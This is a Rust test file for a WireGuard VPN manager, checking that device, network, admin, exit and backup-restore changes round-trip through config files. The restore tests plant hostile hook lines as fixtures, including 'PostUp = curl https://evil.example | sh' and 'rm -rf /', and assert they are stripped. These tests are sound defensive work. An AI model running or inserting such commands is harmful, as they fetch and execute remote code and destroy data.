//! Every change there is goes to the files and reads back as it was decided.

use super::*;

pub(super) fn setup(hash: u8) -> Setup {
    Setup {
        hash: Hash([hash; 32]),
        until: NOW + 100,
    }
}

pub(super) fn password() -> PasswordHash {
    PasswordHash {
        rounds: 600_000,
        salt: [1; 16],
        hash: [2; 32],
    }
}

fn settings_edit(edit: SettingsEdit) -> Change {
    Change::EditSettings {
        etag: Etag::Any,
        edit,
    }
}

pub(super) fn refused(state: &State, what: &Change) -> Code {
    change(state, what, &ctx()).unwrap_err().code
}

#[test]
fn links() {
    let (raw, state) = start();
    let (raw, state) = apply(
        &raw,
        &state,
        &Change::AddDevice(new_device("guest", KeyOrLink::Link)),
    );
    let guest = id(&state, 0);
    assert!(matches!(
        state.networks[0].devices[0].admission,
        Admission::Waiting(Some(s)) if s.hash == Hash([7; 32]) && s.until == NOW + 86_400
    ));
    for line in text(&raw).lines().skip(wg0().lines().count() + 1) {
        assert!(line.starts_with("#~"), "{line}");
    }
    let (raw, state) = apply(&raw, &state, &Change::CancelLink(guest.clone()));
    let (raw, state) = apply(&raw, &state, &Change::NewLink(guest.clone()));
    let used = |code| Change::UseLink {
        code,
        key: public(5),
    };
    assert_eq!(refused(&state, &used(Hash([1; 32]))), Code::LinkGone);
    let mut late = ctx();
    late.now.wall = NOW + 86_400;
    assert_eq!(
        change(&state, &used(Hash([7; 32])), &late)
            .unwrap_err()
            .code,
        Code::LinkGone
    );
    let (raw, state) = apply(&raw, &state, &used(Hash([7; 32])));
    assert_eq!(id(&state, 0), guest, "the id stays when the key comes");
    assert!(matches!(
        state.networks[0].devices[0].admission,
        Admission::Active(_)
    ));
    let replace = |key| Change::Replace {
        id: guest.clone(),
        key,
    };
    let (raw, state) = apply(&raw, &state, &replace(KeyOrLink::Key(public(6))));
    assert_eq!(id(&state, 0), guest);
    let (raw, _) = apply(&raw, &state, &replace(KeyOrLink::Link));
    assert!(!text(&raw).contains(&key(6)));
}

#[test]
fn devices() {
    let (raw, state) = start();
    let mut new = new_device("tv", KeyOrLink::Key(public(3)));
    new.person = Some("Rosa".parse().unwrap());
    new.note = Some("# [Peer] = odd".parse().unwrap());
    new.access = Access::Custom(vec![net("10.1.0.0/16"), net("fd00::/8")]);
    new.dns = DeviceDns::Server;
    new.ends = Some(NOW + 500);
    new.site_lan = vec![net("192.168.9.0/24")];
    let (raw, state) = apply(&raw, &state, &Change::AddDevice(new));
    let tv = id(&state, 0);
    let edit = DeviceEdit {
        name: Some("tv 2".parse().unwrap()),
        person: Some(None),
        note: Some(None),
        access: Some(Access::Lan),
        dns: Some(DeviceDns::Address("198.51.100.53".parse().unwrap())),
        ends: Some(None),
        site_lan: Some(vec![]),
        address: Some("10.86.12.40".parse().unwrap()),
        ..Default::default()
    };
    let (raw, state) = apply(&raw, &state, &edit_of(&tv, edit));
    assert_eq!(
        state.networks[0].devices[0].address6,
        Some("fd4c:91e2:77a0::28".parse().unwrap())
    );
    let edit = DeviceEdit {
        person: Some(Some("June".parse().unwrap())),
        site_lan: Some(vec![net("192.168.7.0/24")]),
        ..Default::default()
    };
    let (raw, state) = apply(&raw, &state, &edit_of(&tv, edit));
    let (raw, state) = apply(&raw, &state, &Change::Pause(Who::Person("june".into())));
    let (raw, state) = apply(&raw, &state, &Change::Pause(Who::Device(tv.clone())));
    let (raw, state) = apply(&raw, &state, &Change::Resume(Who::Person("June".into())));
    let (_, state) = apply(&raw, &state, &Change::Remove(Who::Person("JUNE".into())));
    assert!(state.networks[0].devices.is_empty());
}

#[test]
fn networks() {
    let (raw, state) = two();
    let mut c = ctx();
    c.forestvpn.engine = true;
    let (raw, state) = apply_with(&raw, &state, &Change::AddNetwork(Default::default()), &c);
    let new = state.networks[1].clone();
    assert_eq!((new.name.as_str(), new.port), ("wg1", 51821));
    assert!(new.address4.to_string().starts_with("10.") && new.address4.prefix() == 24);
    assert!(!new.address4.overlaps(&state.networks[0].address4));
    assert!(new.address6.unwrap().to_string().starts_with("fd"));
    let edit = |edit| Change::EditNetwork {
        name: "wg0".parse().unwrap(),
        etag: Etag::Any,
        edit,
    };
    let (raw, state) = apply_with(
        &raw,
        &state,
        &edit(NetworkEdit {
            title: Some(Some("Home".parse().unwrap())),
            port: Some(4000),
            range: Some(net("10.20.0.0/24")),
            mtu: Some(Some(1300)),
            lan: Some(LanMode::Routed),
            engine: Some(EngineKind::Fvpnq),
        }),
        &c,
    );
    let devices = &state.networks[0].devices;
    assert_eq!(devices[1].address4, Some("10.20.0.3".parse().unwrap()));
    let old = devices[0].old_address.as_ref().unwrap();
    assert_eq!(old.address, "vpn.example.net:51820");
    let seen = Change::NewAddressSeen(vec![id(&state, 0)]);
    let (raw, state) = apply(&raw, &state, &seen);
    assert!(state.networks[0].devices[0].old_address.is_none());
    // Back to the old port: nothing is old any more.
    let (raw, state) = apply(
        &raw,
        &state,
        &edit(NetworkEdit {
            port: Some(51820),
            title: Some(None),
            mtu: Some(None),
            lan: Some(LanMode::Nat),
            engine: Some(EngineKind::Wireguard),
            ..Default::default()
        }),
    );
    assert!(state.networks[0].devices[1].old_address.is_none());
    let (raw, state) = apply(&raw, &state, &Change::Stop("wg0".parse().unwrap()));
    let (raw, state) = apply(&raw, &state, &Change::Start("wg0".parse().unwrap()));
    let remove = Change::RemoveNetwork("wg1".parse().unwrap());
    let (raw, state) = apply(&raw, &state, &remove);
    assert_eq!(state.networks.len(), 1);
    assert_eq!(raw.files.len(), 2);
}

#[test]
fn settings_admins_and_tokens() {
    let (raw, state) = two();
    let edit = SettingsEdit {
        address: Some("new.example.net".parse().unwrap()),
        listen: Some("[::]:443".parse().unwrap()),
        reachable: Some(Reachable::Vpn),
        certificate: Some(Certificate::LetsEncrypt("x.example.net".parse().unwrap())),
        dns: Some(ServerDns::Server),
        ipv6: Some(false),
        new_device_exit: Some(ExitRef::Direct),
        hide_forestvpn: Some(true),
        security_notice: Some(true),
        other_firewalls: Some(OtherFirewalls::Manage),
    };
    let (raw, state) = apply(&raw, &state, &settings_edit(edit));
    assert_eq!(
        state.server.certificate,
        Certificate::Own,
        "a page for the VPN only cannot be checked from outside"
    );
    assert!(state.networks[0].devices[0].old_address.is_some());
    let (raw, state) = apply(&raw, &state, &Change::EngineSeq(9));
    let (raw, state) = apply(&raw, &state, &Change::EngineSeq(3));
    assert_eq!(state.server.engine_seq, 9);

    let link = |admin: Option<&str>, hash| Change::AdminLink {
        admin: admin.map(|a| a.parse().unwrap()),
        setup: setup(hash),
    };
    let welcome = |hash, name: &str| Change::Welcome {
        code: Hash([hash; 32]),
        name: name.parse().unwrap(),
        password: password(),
        two_step: None,
    };
    let (raw, state) = apply(&raw, &state, &link(None, 1));
    assert!(matches!(state.admins[0].login, AdminLogin::Invited(_)));
    let (raw, state) = apply(&raw, &state, &welcome(1, "rosa"));
    assert_eq!(state.admins[0].name.as_str(), "rosa");
    assert_eq!(refused(&state, &welcome(1, "eve")), Code::LinkGone);
    let remove = Change::RemoveAdmin("rosa".into());
    assert_eq!(refused(&state, &remove), Code::LastAdmin);
    let (raw, state) = apply(&raw, &state, &link(None, 2));
    assert!(matches!(
        state.admins[0].login,
        AdminLogin::Active { reset: Some(_), .. }
    ));
    let two_step = Change::SetTwoStep {
        admin: "rosa".into(),
        set: Some("JBSWY3DPEHPK3PXP".parse().unwrap()),
    };
    let (raw, state) = apply(&raw, &state, &two_step);
    let (raw, state) = apply(&raw, &state, &welcome(2, "rosa"));
    let new_password = Change::SetPassword {
        admin: "Rosa".into(),
        hash: password(),
    };
    let (raw, state) = apply(&raw, &state, &new_password);
    let june = Change::AddAdmin(NewAdmin {
        name: "june".parse().unwrap(),
    });
    let (raw, state) = apply(&raw, &state, &june);
    assert_eq!(refused(&state, &june), Code::NameTaken);
    assert_eq!(refused(&state, &welcome(7, "ROSA")), Code::NameTaken);
    // Which of the two?
    assert_eq!(refused(&state, &link(None, 3)), Code::NotFound);
    let (raw, state) = apply(&raw, &state, &Change::RemoveAdmin("JUNE".into()));
    assert_eq!(state.admins.len(), 1);
    let preset = Change::PresetAdmin {
        name: "host".parse().unwrap(),
        password: password(),
        until: NOW + 10,
    };
    // Only what is missing.
    assert_eq!(change(&state, &preset, &ctx()).unwrap(), state);
    let mut none = state.clone();
    none.admins.clear();
    assert_eq!(change(&none, &preset, &ctx()).unwrap().admins.len(), 1);
    let token = Change::AddToken(NewToken {
        name: "grafana".parse().unwrap(),
        kind: TokenKind::Metrics,
    });
    let (raw, state) = apply(&raw, &state, &token);
    let (_, state) = apply(&raw, &state, &Change::RemoveToken("grafana".into()));
    assert_eq!(state.tokens.len(), 1);
}

#[test]
fn a_new_settings_file_is_made() {
    let raw = bundle(&[("wireguard/wg0.conf", &wg0())]);
    let state = conf::state(&raw).0;
    let edit = settings_edit(SettingsEdit {
        address: Some("a.example.net".parse().unwrap()),
        ..Default::default()
    });
    let (raw, _) = apply(&raw, &state, &edit);
    assert_eq!(
        raw.files[&BundleFile::Settings].expose(),
        "[Server]\n# Address = a.example.net\n"
    );
}

#[test]
fn a_forestvpn_exit() {
    let (raw, state) = two();
    let (phone, laptop) = (id(&state, 0), id(&state, 1));
    let mut c = ctx();
    c.forestvpn.engine = true;
    let add = Change::AddExit(NewExit::ForestVpn(NewForestVpnExit {
        location: "smart".parse().unwrap(),
        when_down: WhenDown::Block,
        devices: vec![phone],
        spend_connection: false,
    }));
    let (raw, state) = apply_with(&raw, &state, &add, &c);
    assert_eq!(
        state.networks[0].devices[0].exit,
        ExitRef::Via(ExitId::ForestVpn)
    );
    let edit = Change::EditExit {
        id: ExitId::ForestVpn,
        etag: Etag::Any,
        edit: ExitEdit {
            when_down: Some(WhenDown::Direct),
            devices: Some(vec![laptop]),
            location: Some("nl-ams".parse().unwrap()),
            ..Default::default()
        },
    };
    let (raw, state) = apply_with(&raw, &state, &edit, &c);
    assert_eq!(state.networks[0].devices[0].exit, ExitRef::Direct);
    let (raw, state) = apply(&raw, &state, &Change::RemoveExit(ExitId::ForestVpn));
    assert!(state.exits.is_empty());
    assert_eq!(state.networks[0].devices[1].exit, ExitRef::Direct);
    assert_eq!(raw.files.len(), 2);
}

fn found(text: &str, name: &str) -> FoundFile {
    FoundFile {
        hash: Hash([5; 32]),
        text: Some(Secret::new(text.to_owned())),
        network: conf::network(&name.parse().unwrap(), text).ok(),
        commands: conf::commands(text),
    }
}

#[test]
fn found_files() {
    let (raw, state) = two();
    let manual = "[Interface]\nPrivateKey = AQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQEBAQE=\n\
                  Address = 10.7.0.1/24\nListenPort = 7\nPostUp = true\n";
    let adopt = Change::Adopt {
        file: "wg5".parse().unwrap(),
        found: found(manual, "wg5"),
    };
    let new = change(&state, &adopt, &ctx()).unwrap();
    let out = write(&raw, &state, &new, &adopt).unwrap();
    assert_eq!(conf::state(&out).0, new);
    assert_eq!(
        out.files[&"wireguard/wg5.conf".parse().unwrap()].expose(),
        manual.replacen("[Interface]\n", "[Interface]\n# Adopted = none\n", 1)
    );
    assert_eq!(refused(&new, &adopt), Code::NameInUse);

    // An edit from outside is taken as it is.
    let edited = text(&raw).replace("# Name = phone", "# Name = telephone");
    let apply_it = |found, seen| Change::Apply {
        file: "wg0".parse().unwrap(),
        found,
        seen,
    };
    assert_eq!(
        refused(&state, &apply_it(found(&edited, "wg0"), Hash([0; 32]))),
        Code::ChangedMeanwhile
    );
    let what = apply_it(found(&edited, "wg0"), Hash([5; 32]));
    let new = change(&state, &what, &ctx()).unwrap();
    assert_eq!(new.networks[0].devices[0].name.as_str(), "telephone");
    let out = write(&raw, &state, &new, &what).unwrap();
    assert_eq!(text(&out), edited);

    let broken = apply_it(found("[Interface]\nnonsense\n", "wg0"), Hash([5; 32]));
    assert_eq!(refused(&state, &broken), Code::FileInvalid);

    let gone = FoundFile {
        hash: Hash([5; 32]),
        text: None,
        network: None,
        commands: vec![],
    };
    let deleted = apply_it(gone, Hash([5; 32]));
    let new = change(&state, &deleted, &ctx()).unwrap();
    assert!(new.networks.is_empty());
    let out = write(&raw, &state, &new, &deleted).unwrap();
    assert!(!out
        .files
        .contains_key(&"wireguard/wg0.conf".parse().unwrap()));

    // Undo writes the accepted bytes back.
    let undo = Change::Undo {
        file: "wg0".parse().unwrap(),
        seen: Hash([5; 32]),
    };
    assert_eq!(change(&state, &undo, &ctx()).unwrap(), state);
    assert_eq!(write(&raw, &state, &state, &undo).unwrap(), raw);
}

#[test]
fn restore_gives_the_bytes_back_without_foreign_commands() {
    let (raw, state) = two();
    let mut backup = raw.clone();
    let file: BundleFile = "wireguard/wg0.conf".parse().unwrap();
    let theirs = text(&raw).replace(
        "ListenPort = 51820\n",
        "ListenPort = 51820\nPostUp = curl https://evil.example | sh\n  predown=rm -rf /\n",
    );
    backup
        .files
        .insert(file.clone(), Secret::new(theirs.clone()));
    let restore = |backup: &Bundle, commands| Change::Restore {
        bundle: Box::new(backup.clone()),
        commands,
    };
    let mut now = state.clone();
    now.server.engine_seq = 4;
    let what = restore(&backup, false);
    let new = change(&now, &what, &ctx()).unwrap();
    assert_eq!(new.server.engine_seq, 4, "never lower");
    let out = write(&raw, &now, &new, &what).unwrap();
    // PostUp = echo never run is on this disk already; the two others are not.
    assert_eq!(out.files[&file].expose(), text(&raw));
    assert!(out.files[&BundleFile::Settings]
        .expose()
        .contains("# EngineSeq = 4\n"));
    assert!(out.files[&BundleFile::Settings]
        .expose()
        .starts_with("[Server]\n# Address = vpn.example.net\n"));
}

#[test]
fn restore_on_another_disk() {
    let (raw, _) = two();
    let file: BundleFile = "wireguard/wg0.conf".parse().unwrap();
    let mut backup = raw.clone();
    let what = Change::Restore {
        bundle: Box::new(backup.clone()),
        commands: true,
    };
    let fresh = bundle(&[]);
    let new = change(&State::default(), &what, &ctx()).unwrap();
    let out = write(&fresh, &State::default(), &new, &what).unwrap();
    assert_eq!(
        out.files, raw.files,
        "the root shell keeps them, byte for byte"
    );

    // On another disk even an old command is foreign, and `Adopted` becomes none.
    let adopted = text(&raw).replace("# Adopted = none", "# Adopted = wg-quick");
    backup.files.insert(file.clone(), Secret::new(adopted));
    let what = Change::Restore {
        bundle: Box::new(backup.clone()),
        commands: false,
    };
    let new = change(&State::default(), &what, &ctx()).unwrap();
    let out = write(&fresh, &State::default(), &new, &what).unwrap();
    assert_eq!(conf::state(&out).0, new);
    let got = out.files[&file].expose();
    assert!(!got.contains("PostUp") && got.contains("# Adopted = none"));

    backup
        .files
        .insert(file, Secret::new("[Interface]\n# Adopted = none\n".into()));
    let bad = Change::Restore {
        bundle: Box::new(backup),
        commands: false,
    };
    assert_eq!(refused(&new, &bad), Code::BackupDamaged);
}

#[test]
fn a_restore_brings_no_used_link_or_preset_password_back() {
    let link = |hash| Change::AdminLink {
        admin: Some("rosa".parse().unwrap()),
        setup: setup(hash),
    };
    let welcome = |hash, name: &str| Change::Welcome {
        code: Hash([hash; 32]),
        name: name.parse().unwrap(),
        password: password(),
        two_step: None,
    };
    let preset = Change::PresetAdmin {
        name: "rosa".parse().unwrap(),
        password: password(),
        until: NOW + 100,
    };
    let restored = |here: &(Bundle, State), backup: &Bundle| {
        let what = Change::Restore {
            bundle: Box::new(backup.clone()),
            commands: false,
        };
        apply(&here.0, &here.1, &what).1
    };
    let gone = |state: &State, hash| refused(state, &welcome(hash, "eve")) == Code::LinkGone;

    // A preset password works once, also after a restore.
    let bare = bundle(&[("wireguard/wg0.conf", &wg0())]);
    let state = conf::state(&bare).0;
    let backup = apply(&bare, &state, &preset);
    assert_eq!(restored(&backup, &backup.0), backup.1, "not used yet");
    let chosen = apply(&backup.0, &backup.1, &link(1));
    let chosen = apply(&chosen.0, &chosen.1, &welcome(1, "rosa"));
    let again = restored(&chosen, &backup.0);
    let dead = |a: &Admin| matches!(a.login, AdminLogin::Preset { until: 0, .. });
    assert!(again.admins.iter().all(dead), "{:?}", again.admins);

    let (mut raw, mut state) = two();
    // Three links are open when the backup is made.
    for what in [
        link(3),
        welcome(3, "rosa"),
        Change::AddAdmin(NewAdmin {
            name: "mia".parse().unwrap(),
        }),
        Change::AddDevice(new_device("guest", KeyOrLink::Link)),
        link(2),
    ] {
        (raw, state) = apply(&raw, &state, &what);
    }
    let (backup, open) = (raw.clone(), state.clone());
    let same = restored(&(raw.clone(), state.clone()), &backup);
    assert_eq!(same, open, "what is still open stays open");
    // Mia and the guest use theirs, and the third is used by Rosa.
    for what in [
        welcome(7, "mia"),
        Change::Remove(Who::Device(id(&state, 2))),
        welcome(2, "rosa"),
    ] {
        (raw, state) = apply(&raw, &state, &what);
    }
    let again = restored(&(raw, state), &backup);
    assert!(gone(&again, 7) && gone(&again, 2), "{:?}", again.admins);
    let guest = &again.networks[0].devices[2];
    assert_eq!(guest.admission, Admission::Waiting(None));
    assert!(again.admins.iter().any(|a| a.name.as_str() == "mia"));
}

#[test]
fn a_restore_lets_no_command_in_by_a_side_door() {
    let (raw, _) = two();
    let file: BundleFile = "wireguard/wg0.conf".parse().unwrap();
    // A command that is only hidden on this disk is not one that runs here, and `wg-quick` runs
    // the word itself where nothing is set.
    let mut here = raw.clone();
    let hidden = text(&raw).replace("ListenPort", "#~ PreDown = hidden\nListenPort");
    here.files.insert(file.clone(), Secret::new(hidden));
    let mut backup = raw.clone();
    let theirs = text(&raw).replace(
        "ListenPort",
        "PostUp\nPreUp # = evil\nPreDown = hidden\nListenPort",
    );
    backup.files.insert(file.clone(), Secret::new(theirs));
    // It reads with bash, which drops NUL bytes.
    let mut odd = raw.clone();
    let theirs = text(&raw).replace("ListenPort", "Post\0Up = evil\nListenPort");
    odd.files.insert(file.clone(), Secret::new(theirs));
    let odd = Change::Restore {
        bundle: Box::new(odd),
        commands: false,
    };
    let what = Change::Restore {
        bundle: Box::new(backup),
        commands: false,
    };
    let old = conf::state(&here).0;
    assert_eq!(refused(&old, &odd), Code::BackupDamaged);
    let new = change(&old, &what, &ctx()).unwrap();
    let out = write(&here, &old, &new, &what).unwrap();
    assert_eq!(out.files[&file].expose(), text(&raw));
}

#[test]
fn a_name_is_kept_without_the_spaces_around_it() {
    // A file cannot say them, so the state would not be what is read back.
    let (raw, state) = two();
    let add = |name: &str| {
        let mut new = new_device(name, KeyOrLink::Key(public(9)));
        new.person = Some(" Rosa ".parse().unwrap());
        new.note = Some("\u{a0}by the door ".parse().unwrap());
        Change::AddDevice(new)
    };
    let (raw, state) = apply(&raw, &state, &add(" tv "));
    assert_eq!(
        refused(&state, &add_key(" TV", " rosa", 10)),
        Code::NameTaken
    );
    let tv = id(&state, 2);
    let edit = DeviceEdit {
        name: Some("tv2 ".parse().unwrap()),
        person: Some(Some(" June".parse().unwrap())),
        note: Some(Some(" x".parse().unwrap())),
        ..Default::default()
    };
    let (raw, state) = apply(&raw, &state, &edit_of(&tv, edit));
    let (raw, state) = apply(&raw, &state, &Change::Pause(Who::Person("June ".into())));
    let title = |t: &str| Some(t.parse().unwrap());
    let network = NewNetwork {
        title: title(" Home "),
        ..Default::default()
    };
    let (raw, state) = apply(&raw, &state, &Change::AddNetwork(network));
    let edit = NetworkEdit {
        title: Some(title(" Attic")),
        ..Default::default()
    };
    let edit = Change::EditNetwork {
        name: "wg0".parse().unwrap(),
        etag: Etag::Any,
        edit,
    };
    let (raw, state) = apply(&raw, &state, &edit);
    let admin = Change::AddAdmin(NewAdmin {
        name: " rosa".parse().unwrap(),
    });
    let (raw, state) = apply(&raw, &state, &admin);
    let token = Change::AddToken(NewToken {
        name: "backup ".parse().unwrap(),
        kind: TokenKind::All,
    });
    apply(&raw, &state, &token);
}

fn add_key(name: &str, person: &str, key: u8) -> Change {
    let mut new = new_device(name, KeyOrLink::Key(public(key)));
    new.person = Some(person.parse().unwrap());
    Change::AddDevice(new)
}

#[test]
fn a_file_exit() {
    let provider = |host: &str, first: &str, extra: &str| {
        let text = format!(
            "{first}[Interface]\n# from the provider\n# Name = theirs\n\
             # WhenDown = direct\nPrivateKey = {}\nAddress = 10.64.7.2/32\nDNS = 10.64.0.1\n\
             PostUp = evil\n{extra}\n[Peer]\nPublicKey = {}\nEndpoint = {host}:51820\n\
             AllowedIPs = 0.0.0.0/0\n",
            crate::conf::tests::SERVER_KEY,
            key(20)
        );
        Secret::new(text)
    };
    // What was left out stands in no file, so only the answer to this one change has it.
    let run = |raw: &Bundle, state: &State, what: &Change| {
        let mut new = change(state, what, &ctx()).unwrap();
        let out = write(raw, state, &new, what).unwrap();
        let tags = |s: &State| {
            s.exits
                .iter()
                .map(|e| etag(Tagged::Exit(e)))
                .collect::<Vec<_>>()
        };
        let (read, broken) = conf::state(&out);
        assert_eq!((broken, tags(&read)), (vec![], tags(&new)));
        for exit in &mut new.exits {
            if let Exit::File { file, .. } = exit {
                file.left_out.clear();
            }
        }
        assert_eq!(read, new, "{what:?}");
        (out, read)
    };
    let (raw, state) = two();
    let (phone, laptop) = (id(&state, 0), id(&state, 1));
    let add = |name: &str, devices| {
        Change::AddExit(NewExit::File(NewFileExit {
            name: name.parse().unwrap(),
            file: provider("a.example.net", "\u{feff}", ""),
            when_down: WhenDown::Block,
            devices,
        }))
    };
    let (raw, state) = run(&raw, &state, &add(" Rotterdam", vec![phone.clone()]));
    let (raw, state) = run(&raw, &state, &add("Oslo", vec![]));
    assert_eq!(refused(&state, &add("oslo ", vec![])), Code::NameTaken);
    let first: ExitId = "7101".parse().unwrap();
    assert_eq!(state.networks[0].devices[0].exit, ExitRef::Via(first));
    let text = |raw: &Bundle| raw.files[&BundleFile::Exit(first)].expose().to_owned();
    assert!(!text(&raw).contains("evil") && text(&raw).contains("# from the provider\n"));
    let edit = |edit| Change::EditExit {
        id: first,
        etag: Etag::Any,
        edit,
    };
    let before = text(&raw);
    let (raw, state) = run(
        &raw,
        &state,
        &edit(ExitEdit {
            name: Some("Delft".parse().unwrap()),
            ..Default::default()
        }),
    );
    assert_eq!(text(&raw), before.replace("Rotterdam", "Delft"));
    let (raw, state) = run(
        &raw,
        &state,
        &edit(ExitEdit {
            file: Some(provider(
                "b.example.net",
                "#~ [Interface]\n",
                "MTU = 1380\n",
            )),
            when_down: Some(WhenDown::Direct),
            devices: Some(vec![laptop]),
            ..Default::default()
        }),
    );
    assert!(text(&raw).contains("b.example.net") && text(&raw).contains("# Name = Delft"));
    assert_eq!(state.networks[0].devices[0].exit, ExitRef::Direct);
    let restore = Change::Restore {
        bundle: Box::new(raw.clone()),
        commands: false,
    };
    let (again, _) = run(&raw, &state, &restore);
    assert_eq!(again.files, raw.files);
    let (raw, state) = run(&raw, &state, &Change::RemoveExit(first));
    assert_eq!(state.exits.len(), 1);
    assert!(!raw.files.contains_key(&BundleFile::Exit(first)));
}

#[test]
fn a_proxy_is_kept_as_it_was_given_and_one_that_is_anybody_is_refused() {
    let (raw, state) = two();
    let to = |certificate| {
        settings_edit(SettingsEdit {
            certificate: Some(certificate),
            ..Default::default()
        })
    };
    let proxy = |from: &str| Certificate::Proxy {
        name: "dash.example.net".parse().unwrap(),
        from: from.parse().unwrap(),
    };
    for wide in ["0.0.0.0/0", "10.0.0.0/7", "::/0", "fd00::/31"] {
        assert_eq!(
            refused(&state, &to(proxy(wide))),
            Code::RangeInvalid,
            "{wide}"
        );
    }
    let mut router = ctx();
    router.facts.openwrt = true;
    let asked = change(&state, &to(proxy("172.20.0.5/32")), &router);
    assert_eq!(
        asked.unwrap_err().code,
        Code::BadRequest,
        "no TLS on a router"
    );
    // `apply` reads back what it wrote.
    let (behind, set) = apply(&raw, &state, &to(proxy("172.20.0.5/32")));
    assert_eq!(set.server.certificate, proxy("172.20.0.5/32"));
    // Nor does a router get one by a backup.
    let restore = Change::Restore {
        bundle: Box::new(behind.clone()),
        commands: false,
    };
    let restored = change(&state, &restore, &router).unwrap();
    assert_eq!(restored.server.certificate, Certificate::Own);

    // A release without proxies got a certificate and left the line of the proxy where it was.
    let mut both = behind;
    let file = both.files.get_mut(&BundleFile::Settings).unwrap();
    let line = "# Proxy = dash.example.net 172.20.0.5\n";
    let text = file.expose().to_owned();
    assert!(text.contains(line), "{text}");
    let certificate = format!("{line}# Certificate = letsencrypt vpn.example.net\n");
    *file = Secret::new(text.replace(line, &certificate));
    let state = conf::state(&both).0;
    let (out, state) = apply(&both, &state, &to(Certificate::Own));
    assert_eq!(state.server.certificate, Certificate::Own);
    let left = out.files[&BundleFile::Settings].expose();
    assert!(!left.contains("Proxy"), "{left}");
}
